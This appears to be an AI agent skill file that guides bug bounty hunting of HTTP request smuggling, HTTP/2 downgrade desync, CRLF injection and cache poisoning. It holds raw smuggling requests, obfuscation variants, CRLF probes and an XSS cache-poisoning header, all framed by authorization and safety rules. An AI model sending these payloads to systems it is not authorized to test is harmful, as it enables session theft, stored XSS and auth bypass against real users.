---
name: http-smuggling
description: "Hunt HTTP request smuggling (CL.TE, TE.CL, H2.CL, H2.TE). Cause: front-end proxy and back-end server disagree on where one request ends and the next begins (Content-Length vs Transfer-Encoding header parsing inconsistency). CL.TE: front-end uses CL, back uses TE → smuggle by sending TE: chunked but with body that fits CL count. TE.CL: opposite. H2.CL: HTTP/2 downgrade, smuggle CL into HTTP/1.1 back-end. Detection tools: Burp HTTP Request Smuggler extension, smuggler.py, h2csmuggler. Confirm: time-delay technique (smuggled GET with 30s timeout) — if front-end returns slow on next victim request, smuggling works. Validate: cache poisoning chain (smuggle request that gets cached for victim), credential theft (smuggle X-Forwarded-For override that captures next user's cookies), bypass auth (smuggled internal-path request). Real paid examples from major CDN deployments. Use when hunting H1 paid programs running CDN+origin stacks, when targeting load balancer / WAF bypass." Elite HTTP Request Smuggling / desync & CRLF/Response-Splitting hunting agent for bug bounty and authorized pentests. ALWAYS activate for: HTTP request smuggling, request desync, HTTP desync, CL.TE, TE.CL, TE.TE, CL.CL, HTTP/2 downgrade smuggling, H2.CL, H2.TE, h2c smuggling, Transfer-Encoding obfuscation, duplicate Content-Length, chunked encoding desync, CRLF injection, HTTP response splitting, header injection, Location/Set-Cookie injection, session fixation via CRLF, web cache poisoning, cache deception, unkeyed header poisoning, client-side desync (CSD), pause-based desync, browser-powered desync, front-end/back-end parsing discrepancy, reverse-proxy/CDN/load-balancer desync, WAF/front-end auth bypass via smuggling, Apache/Tomcat/Nginx/HAProxy/Varnish smuggling, or ANY request to find/test/ exploit request-smuggling-family or CRLF/header-injection vulnerabilities. Covers the full kill chain: recon (front-end + back-end architecture, HTTP/2 surface) → timing-differential detection → safe self-targeted confirmation → HTTP/2 downgrade & h2 CRLF vectors → CRLF/response-splitting → cache-poisoning combo (persist stored XSS on login pages for all visitors) → front-end auth/WAF bypass → false-positive elimination → minimal-impact PoC → report. SERVICE-DISRUPTION AWARE: timing-first, self-request-only proof, never harvests real users' sessions. Token-efficient. 20+ year veteran mindset.
---

# http-smuggling — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-http-smuggling`, `request-smuggling-hunter-agent`, `bug-bounty §HTTP Request Smuggling`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from http-smuggling) ═══

## 17. HTTP REQUEST SMUGGLING
> Lowest dup rate. $5K–$30K. PortSwigger research by James Kettle.

### CL.TE (Content-Length front, Transfer-Encoding back)
```http
POST / HTTP/1.1
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

### Detection
```
1. Burp extension: HTTP Request Smuggler
2. Right-click request → Extensions → HTTP Request Smuggler → Smuggle probe
3. Manual timing: CL.TE probe + ~10s delay = backend waiting for rest of body
```

### Impact Chain
```
Poison next request → access admin as victim
Steal credentials → capture victim's session
Cache poisoning → stored XSS at scale
```

---

## Target-Suitability Matrix (2026 reality check)

The classic CL.TE / TE.CL payloads are NOT universally exploitable in 2026. Modern proxies are RFC 9112 strict by default. Fingerprint the front-end BEFORE investing time.

| Front-end | CL.TE | TE.CL | H2.CL | H2.TE | Notes |
|---|---|---|---|---|---|
| **Nginx ≥ 1.21** | NO | NO | partial (H2 ingress) | partial | RFC-strict; rejects CL+TE with HTTP 400. Verified locally on Nginx 1.27 — all 9 documented variants killed by front-end ([docs/verification/phase2h-smuggling-cachepoison.md](../../docs/verification/phase2h-smuggling-cachepoison.md)). |
| **Caddy 2.x** | NO | NO | — | — | Hardened by default |
| **Envoy ≥ 1.20** | NO | NO | partial | partial | Hardened in most paths |
| **HAProxy ≤ 2.4** | ✓ | ✓ | — | — | **Vulnerable**, see CVE-2021-40346 |
| **AWS ALB + specific upstream** | partial | partial | ✓ | ✓ | Several disclosed-paid reports 2022-2024 |
| **Cloudflare → S3 / Lambda chains** | — | — | ✓ | ✓ | H2-downgrade attacks remain viable |
| **Older F5 BIG-IP (TMM < 16)** | ✓ | — | — | — | Vendor advisories |
| **Citrix ADC / NetScaler (older firmware)** | ✓ | ✓ | — | — | Disclosed in 2020-2022 |
| **Squid 3.x** | ✓ | — | — | — | Older deployments |
| **Apache Traffic Server (older)** | ✓ | ✓ | ✓ | ✓ | PortSwigger research |
| **Custom Python / Go proxies** | ✓ | ✓ | — | — | Frequently miss RFC enforcement |

### Operator fingerprint quick-check

```bash
curl -sI https://target/ | grep -i "Server:"
```

- `nginx/1.21+`, `Caddy`, `envoy` → CL/TE classic is dead — pivot to H2.CL/H2.TE if the front-end speaks HTTP/2, or look for legacy proxies upstream
- `HAProxy`, header points to AWS/CDN → run the full payload matrix
- No Server header → assume hardened, but run a single quick `space-before-colon` probe; if it doesn't 400, dig deeper

### H2.CL / H2.TE (the modern dominant vector)

H2-downgrade smuggling attacks rely on the front-end speaking HTTP/2 to the client and HTTP/1.1 to origin. The downgrade introduces CL/TE confusion because HTTP/2's frame-length headers don't survive the conversion cleanly. Most CDN+origin chains in 2024-2026 use this exact topology.

Tools that send HTTP/2 raw frames (Burp Pro's HTTP Request Smuggler extension, `h2csmuggler`, `smuggler.py`) are the right starting point against CDN-fronted targets. Avoid HTTP/1.1-only test clients (curl, raw sockets) against H2-front-ended targets — you'll send the wrong protocol entirely.

---

## Related Skills & Chains

- **`cache-poison`** — Smuggling + cache is the canonical critical chain; one smuggled request becomes the cached response for every subsequent victim. Chain primitive: CL.TE smuggle a request whose response body contains attacker HTML/JS → front-end cache stores it under a popular URL (`/`, `/login`) → de-sync poisoning where the smuggled request becomes the cached response for the next N victims, persisting for the cache TTL.
- **`auth-bypass`** — Smuggling reaches internal-only routes that the front-end WAF/auth-proxy filters out. Chain primitive: smuggle `GET /admin/users HTTP/1.1` past the front-end ACL that blocks external `/admin/*` → backend processes the smuggled request as if from a trusted internal source → bypass front-end auth by smuggling internal-routed request → admin data in the response queue.
- **`idor`** — Smuggling attaches the NEXT user's session cookies to an attacker-controlled request path. Chain primitive: smuggle `GET /api/me HTTP/1.1` with no cookies → backend pairs it with the next legitimate user's incoming connection cookies → victim's session cookie attached to attacker's smuggled request → attacker reads the response containing victim's PII/tokens.
- **`xss`** — Smuggling injects XSS payloads into the response stream of the next victim without ever appearing in a URL parameter. Chain primitive: smuggled request body contains reflected payload that the backend renders into the next response in the queue → next visitor to `/` receives attacker HTML inline → reflected XSS at every visitor without any URL parameter visible to them or to logs.
- **`security-arsenal`** — Reach for the smuggling payload bank (CL.TE / TE.CL / TE.TE obfuscations, H2.CL downgrade probes, h2csmuggler one-liners, Burp HTTP Request Smuggler extension config) and the time-delay confirmation template before manual hex-editing.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical: the smuggled-request effect MUST land on a request issued by a different client/session, not your own follow-up. A timing delta in your own browser alone is parser disagreement, not exploitable smuggling.

---

# ═══ Part 2 — Elite agent playbook (from http-smuggling) ═══

> Supporting `references/` and `payloads/` from this agent are copied into this skill's folder.

# Request Smuggling Hunter Agent — Elite Desync & CRLF Methodology

> **Scope reminder**: Authorized targets only — in-scope bug bounty / pentest / CTF. Verify authorization first.
>
> **⚠️ SERVICE-DISRUPTION CAUTION (read every time).** This is the one web class that can take a site down or
> poison a shared cache for *real users* if you are careless. Operate accordingly:
> - **Detect with timing differentials FIRST.** Never blast smuggle bodies blind.
> - **Prove the primitive on YOUR OWN follow-up request** — your *second* connection/request receives the
>   smuggled prefix. NEVER attempt to capture another person's request/session/cookie.
> - **One desync probe at a time**, low concurrency, no automated flooding/looping (also an Instant-Gaming hard rule).
> - **Never poison a shared/production cache key that real visitors hit.** Use a cache-buster
>   (`?cb=RANDOM`) so only your own request key is affected; describe the mass impact, don't inflict it.
> - Frame the writeup as *"desync primitive enabling theft of arbitrary users' session tokens"* or
>   *"cache poisoning able to persist stored XSS on `<login page>` for all visitors"* — prove the mechanism, *narrate* the scale.

---

## PHASE 0 — READ BEFORE STARTING

Open the reference file that matches the situation, then follow the MASTER WORKFLOW:

- **Detecting / confirming a desync (CL.TE, TE.CL, TE.TE, timing probes)** → `references/desync-detection.md`
- **HTTP/2 target, h2 downgrade, H2.CL/H2.TE, h2c, CRLF in h2 frames** → `references/http2-smuggling.md`
- **CRLF / response splitting / header injection (Location, Set-Cookie, redirect params)** → `references/crlf-injection.md`
- **Web cache poisoning / cache deception combo (the PayPal signin chain)** → `references/cache-poisoning.md`
- **Copy-paste raw request templates (all variants, tiered)** → `payloads/master-payload-list.md`

---

## MASTER WORKFLOW (The Kill Chain)

### STEP 1 — RECON & ARCHITECTURE MAPPING

**Goal**: Confirm there is a *chain of HTTP parsers* (front-end ≠ back-end). Desync only exists where two
hops disagree on message length. CRLF only matters where input reaches a response header.

**Architecture fingerprinting** — is there a front-end in front of the app?
```bash
# CDN / proxy / LB signals in headers (any of these = parser chain → desync candidate)
curl -sI https://TARGET | grep -iE 'server|via|x-cache|cf-ray|x-served-by|x-amz-cf|x-varnish|x-envoy|fastly|akamai|x-forwarded'
#   Via:                → an explicit proxy hop
#   X-Cache / Age       → a cache (→ pair with cache poisoning)
#   cf-ray / Server:cloudflare, x-amz-cf-id, x-served-by(Fastly), x-varnish, x-envoy-* → known front-ends
#   Server changes per path → different back-end pools behind one edge

# Does it speak HTTP/2 at the edge? (then back-end is almost always HTTP/1 → downgrade surface)
curl -sI --http2 https://TARGET -o /dev/null -w '%{http_version}\n'
nmap --script http2-detect -p443 TARGET
```

**Surface checklist** (where the two classes live):
```
DESYNC surface:
  Any host fronted by CDN/LB/reverse-proxy (cf, fastly, akamai, cloudfront, nginx, haproxy, varnish, envoy)
  Endpoints accepting POST (need a body to desync) — login, search, GraphQL, API, form posts
  HTTP/2 front-end + HTTP/1 back-end  → H2.CL / H2.TE downgrade
  Differing back-end pools per path (/, /api, /admin) → cross-pool smuggling
  Keep-alive connections to back-end (connection reuse = the desync delivery vehicle)

CRLF / response-splitting surface:
  Params reflected into Location: (open-redirect endpoints, ?url=, ?return=, ?next=, ?redirect=)
  Params reflected into Set-Cookie (lang=, currency=, tracking ids → session fixation)
  Params reflected into any custom response header (X-*) 
  redirect after login/logout, OAuth callback redirect_uri, ?goto=, ?dest=, ?continue=
```

```bash
# mine historical params that hit redirects/headers (CRLF candidates)
gau --subs TARGET | grep -iE '(\?|&)(url|next|return|redirect|dest|goto|continue|callback|r|u|to)=' | uro | sort -u
```

---

### STEP 2 — DETECTION (timing-differential, SAFE FIRST STEP)

**Rule**: Use **timing**, not body capture, to detect. A correct CL.TE/TE.CL probe makes the back-end
**block waiting for bytes that never come** → a clear, repeatable delay. No real user is touched.

**The two core differential probes** (HTTP/1.1, `Connection: keep-alive`):

**CL.TE probe** — front-end uses `Content-Length`, back-end uses `Transfer-Encoding`. Back-end reads the
chunk terminator `0\r\n\r\n` then *waits* for the next chunk → hang.
```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```
*(Body bytes: `1`,CRLF,`A`,CRLF,`X`. Front-end forwards 4 bytes `1\r\nA\r`. Back-end reads chunk-size `1`,
one byte `A`, expects more → **delay**.)*  → **time-out / long delay = CL.TE present.**

**TE.CL probe** — front-end uses `Transfer-Encoding`, back-end uses `Content-Length`.
```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked

0

X
```
*(Front-end chunk-parses, sees terminating `0\r\n\r\n`, forwards the lot. Back-end reads only 6 bytes per
its CL and waits.)* → **delay = TE.CL present.**

**Baseline discipline (kills false positives):**
- Send a **valid** control request first; record its time.
- A real desync probe should be **~5s+ slower** than baseline, **consistently across 3+ sends**.
- Network jitter is random and small; a desync hang is large and reproducible.

**Transfer-Encoding obfuscation variants** — front-ends/back-ends disagree on *which* of these counts as a
real `Transfer-Encoding: chunked`. Cycle these in the TE header to find the discrepancy (full layouts in
`references/desync-detection.md`):
```
Transfer-Encoding: chunked            (baseline)
Transfer-Encoding : chunked           (space before colon)
Transfer-Encoding:\tchunked           (tab after colon)
Transfer-Encoding:\x0bchunked         (vertical tab \v before value)
Transfer-Encoding: chunked\r\n        ...then a 2nd:  Transfer-Encoding: x   (duplicate TE, 2nd bogus)
Transfer-Encoding\t: chunked          (tab before colon)
Transfer-Encoding: \r\n chunked       (folded / leading newline value)
X: X\r\nTransfer-Encoding: chunked    (line-prefix smuggle)
Transfer-Encoding: "chunked"          (quoted)
Transfer-Encoding: chunkedX / xchunked (value padding)
Content-Length: 6\r\nContent-Length: 5 (duplicate CL — CL.CL discrepancy)
```

**Tooling**: Burp's **HTTP Request Smuggler** extension (Smuggle probe / "Detect" launches exactly these
timing differentials + obfuscation variants automatically and is the safe default). Confirm hits manually.

---

### STEP 3 — CONFIRM SAFELY (prove the primitive on YOUR OWN request)

Once timing says "desync here", prove it **without touching any real user**: smuggle a prefix that affects
**your own next request** on the same connection. The canonical safe proof:

**CL.TE → make the back-end mis-route your own follow-up** (uses two of *your* requests):
```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 49
Transfer-Encoding: chunked

0

GET /404-smuggled-MARKER HTTP/1.1
X-Ignore: x
```
Then immediately send a normal `GET / HTTP/1.1` on the **same keep-alive connection**. If your *second*
request gets the response for `/404-smuggled-MARKER` (your unique marker) → desync **confirmed**. You only
ever read your own smuggled path's response.

**Safe-proof rules:**
- Use a **unique, harmless marker path** (`/smuggle-test-<rand>`) that 404s — never a real admin/user URL.
- Send **both requests yourself** on the same connection; observe only *your* responses.
- Do **not** leave a request "hanging" against the shared connection pool in a way that captures the next
  real visitor — that is the line you do not cross. Prove with self-paired requests; *describe* the cross-user impact.
- In Burp Repeater: enable **"Send" tab group → single connection**, or use the Request Smuggler's
  "Confirm" function which pairs the smuggle + a probe on one socket.

---

### STEP 4 — HTTP/2 SPECIFIC (modern stacks — Basecamp $7.5k lives here)

Modern edges speak HTTP/2; back-ends usually still speak HTTP/1.1, so the edge **downgrades**. Smuggling
hides in the rewrite. See `references/http2-smuggling.md` for frame-level detail.

**H2.CL** — send an HTTP/2 request with an explicit `content-length` that **lies** about the body. On
downgrade the edge emits HTTP/1 with your bogus CL → back-end desyncs.
```
:method POST   :path /   :authority TARGET
content-length: 0        <-- lie; real body follows and gets treated as a new request
<body>: GET /smuggled HTTP/1.1\r\nHost: TARGET\r\n...
```

**H2.TE** — inject `transfer-encoding: chunked` as an HTTP/2 header. HTTP/2 has no chunked encoding, so a
*correct* edge drops it; a buggy edge forwards it to the HTTP/1 back-end → TE desync after downgrade.

**CRLF in h2 header names/values** — HTTP/2 is binary so `\r\n` is *data*, not a delimiter. If the edge
naively concatenates h2 headers into an HTTP/1 string, a `\r\n` inside a header **value** splits into new
headers / a smuggled request line:
```
header value:  foo\r\nTransfer-Encoding: chunked   (h2→h1 injects a real TE header)
header value:  foo\r\n\r\nGET /smuggled HTTP/1.1\r\nHost: TARGET   (full request injection)
```
Also try **h2c upgrade smuggling** (`Upgrade: h2c` against an h2c-capable edge) and **0.\r\n CRLF in the
`:path`/`:authority`** pseudo-headers.

---

### STEP 5 — CRLF INJECTION / RESPONSE SPLITTING

When raw `\r\n` (`%0d%0a`) in a parameter reaches a response header, you inject headers or split the
response. See `references/crlf-injection.md`.

**Probe** (in any param reflected into `Location:`/`Set-Cookie:`/redirect):
```
?url=%0d%0aSet-Cookie:%20crlf=injected            → adds a Set-Cookie header you control
?next=https://t/%0d%0aX-Injected:%20true          → arbitrary header
?redirect=%0d%0a%0d%0a<html>pwned</html>           → body split (response splitting)
```
Confirm by reading the **response headers** — your injected `X-Injected: true` / `Set-Cookie: crlf=...`
appears verbatim. Encodings to cycle when `%0d%0a` is filtered: `%0d%0a`, `%0a`, `%0d`, `%23%0d%0a`,
`%E5%98%8A%E5%98%8D` (overlong/unicode CR-LF), `\r\n` literal, double-encode `%250d%250a`.

**Impact escalation:**
- `Set-Cookie:` injection → **session fixation** (set a known SID before victim logs in) → ATO.
- Split a full HTML body → reflected/stored-style **XSS** in a trusted origin.
- Header injection → cache-key/`Vary` manipulation → feeds the cache-poisoning combo (Step 6).
- Real example: **CRLF Injection in urllib** (#590020, 341▲); **Shopify/pitchfork Rack 3 response header
  injection** (#2279572, 136▲).

---

### STEP 6 — CACHE-POISONING COMBO (the $20k / $18.9k chain)

The highest-paying play: turn a *transient* desync or an *unkeyed* input into a **persistent** malicious
response in a shared cache → stored XSS for **every** visitor of a sensitive page. This is the PayPal
**`paypal.com/signin`** chain (#488147 $18,900, then the bypass #510152 $20,000 — the #1 upvoted report in
the corpus). Full methodology in `references/cache-poisoning.md`.

**Two routes:**
1. **Smuggle → poison**: smuggle a request whose *response* (a redirect/XSS body) gets stored under a
   victim URL's cache key. Next visitor of that URL is served your payload.
2. **Unkeyed-input poison** (no desync needed): find a header **not in the cache key** that still changes
   the response (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Forwarded-For`, `X-Host`, `X-Original-URL`).
   Send it once with a malicious value to a cacheable URL → the poisoned response is cached and served to all.

```http
GET /signin?cb=ATTACKER123 HTTP/1.1            <-- cache-buster so ONLY your key is touched
Host: TARGET
X-Forwarded-Host: evil.attacker.com"><script>alert(document.domain)</script>
```
**Safe-PoC rule:** always poison a **unique cache-buster key** you invent, prove the reflected/stored
payload comes back *cached* (`X-Cache: HIT`, rising `Age:`), then **stop** — do not poison the real
key path that serves visitors.

**Find unkeyed inputs**: Burp **Param Miner** ("Guess headers" / "Guess cache key"). Look for a header that
changes the body but where two requests with/without it return the *same cached* `X-Cache: HIT`.

---

### STEP 7 — FRONT-END AUTH / WAF BYPASS VIA SMUGGLING

Edge enforces auth/WAF on the *visible* request; the smuggled prefix the back-end processes **bypasses
that enforcement**. Smuggle a request to a path the edge would block but the back-end trusts.

- **LINE admin** (#740037, 563▲): smuggled request reached `admin-official.line.me` internals → ATO.
- Smuggle `GET /admin` (or an internal-only path) inside a body so the edge ACL never sees it.
- Bypass IP allow-lists by smuggling a request that the back-end believes came from the trusted front-end.
- WAF bypass: the malicious request rides as a *body* the WAF doesn't inspect, then is parsed as a request.
```http
POST /allowed HTTP/1.1
Host: TARGET
Content-Length: 60
Transfer-Encoding: chunked

0

GET /admin/internal HTTP/1.1
Host: TARGET
X: x
```

---

### STEP 8 — CLIENT-SIDE & PAUSE-BASED DESYNC (no shared back-end needed)

- **Client-Side Desync (CSD)** — the *victim's own browser* is the desync engine; a poisoned connection in
  the browser's pool prepends attacker content to the victim's next request to the same origin. Detect with
  the same timing logic but against an endpoint that reflects/ignores a body on a `Connection: keep-alive`
  GET. (Apache CVE-2024-21733, IBB #2327341, $4,660.)
- **Pause-based desync** — exploit a back-end read **timeout**: send headers, pause, then the smuggled
  bytes arrive after the front-end has "completed" the request. (Apache HTTPD, #1667974, $4,000.)
Treat both as advanced confirmations once a basic discrepancy is found; see `references/desync-detection.md`.

---

### STEP 9 — FALSE-POSITIVE ELIMINATION (credibility-critical)

| Observation | False-positive check |
|---|---|
| Probe was slow | Re-send 3–5×. Is the delay **consistent and large (~5s+)**, or random jitter? Compare to a valid baseline request on the same socket. |
| Slow once, fast after | Likely a cold cache / TLS handshake / retry — **not** a desync. Desync hang repeats. |
| "Smuggled" 404 appeared | Did **your own** follow-up get it, on the **same connection**? A stray 404 from a normal path is not proof. |
| TE header "worked" | Confirm the back-end actually chunk-decoded (size-prefixed body changes response) — not just a 400. |
| CRLF reflected | Is `\r\n` truly in a **header** (response splitting), or just reflected in the **body** (that's XSS, report as XSS)? |
| Cache "poisoned" | Did you confirm `X-Cache: HIT` + rising `Age` on a **fresh** request, and only on your cache-buster key? |
| HTTP/2 anomaly | Could the edge have simply rejected with `400`/`RST_STREAM`? Real downgrade smuggling changes the *back-end* response, not just an edge error. |

**Retries are the desync hunter's enemy**: many edges silently retry idempotent requests, masking or
faking delays. Use `Connection: close` controls and POST (non-idempotent) to neutralize retry noise.

---

### STEP 10 — CHAINING

```
Desync (CL.TE/TE.CL/H2.x) → prepend to next user's request → mass session/auth-token theft   (Slack 864▲, Zomato, New Relic)
Desync + Web Cache Poisoning → persist stored XSS on login page for ALL visitors             (PayPal signin $20k/$18.9k)
Desync → front-end auth/WAF bypass → reach internal/admin path → ATO                         (LINE admin 563▲)
CRLF Set-Cookie injection → session fixation → account takeover
CRLF response splitting → reflected XSS in trusted origin → cookie/token theft
Unkeyed-header cache poisoning → cached redirect to attacker → mass phishing / stored XSS
H2.CL/H2.TE downgrade → classic desync primitive on "HTTP/2-only" targets others skip        (Basecamp $7.5k)
Transform/Origin-rule newline injection (CDN config) → request manipulation                  (Cloudflare $6k / $3.1k)
```

---

### STEP 11 — PoC & REPORTING

**Minimum PoC (safe):**
```
1. Architecture proof: headers showing front-end+back-end (Via/X-Cache/cf-ray/http2).
2. Timing evidence: baseline time vs probe time, 3+ consistent samples (screenshot Burp timer).
3. Primitive proof: YOUR second request received YOUR unique smuggled marker path — on one connection.
4. (If CRLF) response headers showing your injected X-Injected/Set-Cookie.
5. (If cache) X-Cache: HIT + Age on your cache-buster key, payload served from cache.
6. Impact narration: "this primitive lets an attacker prepend to arbitrary users' requests, enabling
   mass session-token theft" / "persist stored XSS on <page> for every visitor". DO NOT actually harvest.
7. CVSS: desync w/ session theft or cache-poison stored XSS → 9.x Critical; CRLF header inj → 6–7 High.
8. Remediation: normalize/reject ambiguous CL+TE, prefer HTTP/2 end-to-end, validate h2→h1 downgrade,
   strip CR/LF from header-bound input, add untrusted headers to cache key.
```

**Report template:**
```
## Vulnerability: HTTP Request Smuggling ([CL.TE|TE.CL|H2.CL|H2.TE|CRLF]) on [host]
**Severity**: Critical / High   **CVSS**: 9.x / 7.x

### Summary
[Front-end X and back-end Y disagree on request length, allowing request prefixing / cache poisoning.]

### Steps to Reproduce (safe PoC)
1. Send timing probe [layout]; observe consistent ~5s delay vs baseline (3 samples).
2. Send confirm payload with unique marker /smuggle-<rand> + follow-up GET / on same connection.
3. Observe follow-up response = smuggled marker's response.

### Impact
An attacker can prepend content to other users' requests → mass session theft / cache-poisoned stored XSS
on [sensitive page] affecting all visitors. (Demonstrated safely against attacker's own requests only.)

### Proof of Concept
[Burp screenshots: timing, paired-connection result, cache HIT]

### Remediation
[As above.]
```

---

## TOOLCHAIN (efficiency-ranked)

```
Phase            Tool                                  Purpose
──────────────────────────────────────────────────────────────────────────────
Arch recon       curl -I, nmap http2-detect            Spot front-end/back-end + HTTP/2
Detection        Burp HTTP Request Smuggler (Smuggle)  Auto timing-differential + TE obfuscation probes (SAFE default)
Confirm          Burp Repeater (single connection)     Self-paired smuggle proof
HTTP/2           Burp (h2 native), h2csmuggler         H2.CL/H2.TE, h2c upgrade smuggling
CRLF             Burp Repeater / Intruder, crlfuzz     %0d%0a in redirect/Location params
Cache            Burp Param Miner (Guess headers/key)  Unkeyed-input + cache-key discovery
Smuggle craft    smuggler.py (defparam)                Scripted CL.TE/TE.CL/TE.TE mutation generation
Collab           Burp Collaborator                     OOB confirmation of pause/CSD vectors
Reporting        Markdown template                     Safe, impact-narrated writeup
```

> MCP note: this workspace has **Burp Suite MCP** (`mcp__burp__*`) — use it to send HTTP/1 & HTTP/2,
> drive Repeater tabs on a single connection, and replay desync probes rather than ad-hoc curl.

---

## QUICK-REFERENCE CHEATSHEET (variant → layout → detection signal)

| Variant | Front-end / Back-end | Key header layout | Detection signal |
|---|---|---|---|
| **CL.TE** | FE: Content-Length, BE: Transfer-Encoding | `CL: 4` + `TE: chunked`, body `1\r\nA\r\nX` | BE hangs waiting for next chunk → **delay** |
| **TE.CL** | FE: Transfer-Encoding, BE: Content-Length | `CL: 6` + `TE: chunked`, body `0\r\n\r\nX` | BE reads CL bytes, waits → **delay** |
| **TE.TE** | both TE, disagree on obfuscation | `TE: chunked` + obfuscated 2nd `TE` | one hop ignores the obfuscated one → desync |
| **CL.CL** | duplicate Content-Length | `CL: 6` + `CL: 5` | hops pick different CL → trailing-byte desync |
| **H2.CL** | h2 FE downgrades, bogus content-length | h2 `content-length: 0` + real body | smuggled body becomes new req post-downgrade |
| **H2.TE** | h2 FE forwards bogus `transfer-encoding` | h2 `transfer-encoding: chunked` | BE chunk-parses downgraded req → desync |
| **h2 CRLF** | `\r\n` in h2 header value | value `x\r\nTransfer-Encoding: chunked` | injected header/request appears at BE |
| **CRLF resp-split** | param → response header | `?url=%0d%0aX-Injected:%20true` | injected header in **response** |
| **CSD** | victim browser pool | keep-alive GET reflecting body | poisoned browser connection prefixes next req |
| **Pause-based** | BE read-timeout | headers, pause, then smuggled bytes | smuggle delivered after FE "completes" |
| **Unkeyed cache** | header not in cache key | `X-Forwarded-Host: evil` to cacheable URL | poisoned `X-Cache: HIT` response served to all |

---

## REAL PAID EXAMPLES (study these)

| Bounty / ▲ | Program | Lesson |
|---|---|---|
| $20,000 / 2675▲ | PayPal | Bypass (#510152) re-enabling **stored XSS on paypal.com/signin** via cache poisoning — #1 upvoted in corpus |
| $18,900 | PayPal | Original **stored XSS on /signin via cache poisoning** (#488147) — the smuggle→poison→persist chain |
| $7,500 | Basecamp | **HTTP Request Smuggling via HTTP/2** (#1211724) — H2.CL/H2.TE downgrade on a "modern" stack |
| $6,000 | Cloudflare | **Smuggling in Transform Rules** via hex escape sequences (#1478633) — CDN config newline injection |
| $4,660 | IBB | **Apache Tomcat** smuggling CVE-2023-45648 (#2299692) |
| $4,660 | IBB | **Apache Tomcat client-side desync** CVE-2024-21733 (#2327341) |
| $4,000 | IBB | **Pause-based desync in Apache HTTPD** (#1667974) |
| $3,100 | Cloudflare | **Origin Rules host_header newline** smuggling (#1575912) |
| 864▲ / $864 | Slack | **Mass account takeovers** via smuggling on slackb.com — steal sessions at scale |
| 563▲ | LINE | Smuggling on **admin-official.line.me → ATO** (front-end auth bypass) |
| 558▲ | Zomato | Stealing **X-Access-Token in bulk** via smuggling on api.zomato |
| 490▲ | New Relic | **Password theft** at login.newrelic.com via smuggling |
| 341▲ | IBB | **CRLF Injection in urllib** (#590020) |
| 136▲ | Shopify | **HTTP Response Header Injection** in pitchfork + Rack 3 (#2279572) |

---

## CURATED PAID REPORTS (from request_smuggling.md §9)

| Bounty | Program | Report | Link |
|---:|---|---|---|
| $20,000 | PayPal | Bypass for #488147 enables stored XSS on paypal.com/signin again | hackerone.com/reports/510152 |
| $18,900 | PayPal | Stored XSS on paypal.com/signin via cache poisoning | hackerone.com/reports/488147 |
| $7,500 | Basecamp | HTTP Request Smuggling via HTTP/2 | hackerone.com/reports/1211724 |
| $6,000 | Cloudflare | HTTP Request Smuggling in Transform Rules (hex escape sequences) | hackerone.com/reports/1478633 |
| $5,000 | Aiven Ltd | Grafana RCE via SMTP server parameter injection | hackerone.com/reports/1200647 |
| $4,660 | IBB | Request Smuggling in Apache Tomcat (CVE-2023-45648) | hackerone.com/reports/2299692 |
| $4,660 | IBB | CVE-2024-21733 Apache Tomcat HTTP Request Smuggling (Client-Side Desync) | hackerone.com/reports/2327341 |
| $4,660 | IBB | Possibility of Request smuggling attack | hackerone.com/reports/2280391 |
| $4,000 | IBB | Pause-based desync in Apache HTTPD | hackerone.com/reports/1667974 |
| $3,100 | Cloudflare | HTTP request smuggling with Origin Rules using newlines in host_header | hackerone.com/reports/1575912 |

## TOP-COMMUNITY REPORTS (from request_smuggling.md §10)

| ▲ | Program | Report | Link |
|---:|---|---|---|
| 864 | Slack | Mass account takeovers using HTTP Request Smuggling on slackb.com | hackerone.com/reports/737140 |
| 563 | LY Corporation | Request smuggling on admin-official.line.me → account takeover | hackerone.com/reports/740037 |
| 558 | Eternal | Stealing Zomato X-Access-Token in Bulk via smuggling on api.zomato | hackerone.com/reports/771666 |
| 490 | New Relic | Password theft login.newrelic.com via Request Smuggling | hackerone.com/reports/498052 |
| 341 | IBB | CRLF Injection in urllib | hackerone.com/reports/590020 |
| 299 | Helium | HTTP request Smuggling | hackerone.com/reports/867952 |
| 159 | GSA Bounty | HTTP Request Smuggling on labs.data.gov | hackerone.com/reports/726773 |
| 139 | Visma Public | HTTP Request Smuggling at app.workbox.dk | hackerone.com/reports/919988 |
| 136 | Shopify | HTTP Response Header Injection in shopify/pitchfork + Rack 3 | hackerone.com/reports/2279572 |

---

## MINDSET: TOP 1% HUNTER RULES

1. **Timing first, always.** A safe consistent delay tells you everything; body capture risks real users.
2. **Prove on your own second request.** Never harvest a stranger's session — pair your own requests on one socket.
3. **Architecture is the tell.** No front-end/back-end split = no desync. `Via`, `X-Cache`, `cf-ray`, HTTP/2 = go.
4. **HTTP/2 targets are under-hunted.** Everyone assumes h2 is safe; the *downgrade* to h1 is where the gold is (Basecamp $7.5k).
5. **Pair smuggling with cache poisoning.** Transient desync → permanent stored XSS is the $20k multiplier.
6. **Obfuscated TE is a menu.** Space/tab/vtab/duplicate/line-prefix — try them all; one combo splits the parsers.
7. **CRLF is a real bug, not a curiosity.** Set-Cookie injection → session fixation → ATO; header→cache key → poisoning.
8. **Kill false positives ruthlessly.** Retries and jitter fake delays; require 3+ consistent samples vs baseline.
9. **Be minimal — this class disrupts service.** One probe at a time, cache-buster keys, no looping/flooding.
10. **Narrate the scale, don't inflict it.** Prove the mechanism on yourself; describe "all users" impact in prose. That earns the bounty without harming anyone.

---

# ═══ Part 3 — Field notes (from bug-bounty) ═══

## HTTP Request Smuggling
- [ ] CL.TE: Content-Length processed by frontend, Transfer-Encoding by backend
- [ ] TE.CL: Transfer-Encoding processed by frontend, Content-Length by backend
- [ ] H2.CL: HTTP/2 downgrade smuggling
- [ ] TE obfuscation: `Transfer-Encoding: xchunked`, tab prefix, space prefix
- [ ] Use Burp "HTTP Request Smuggler" extension -- detects automatically

### CL.TE Example
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```
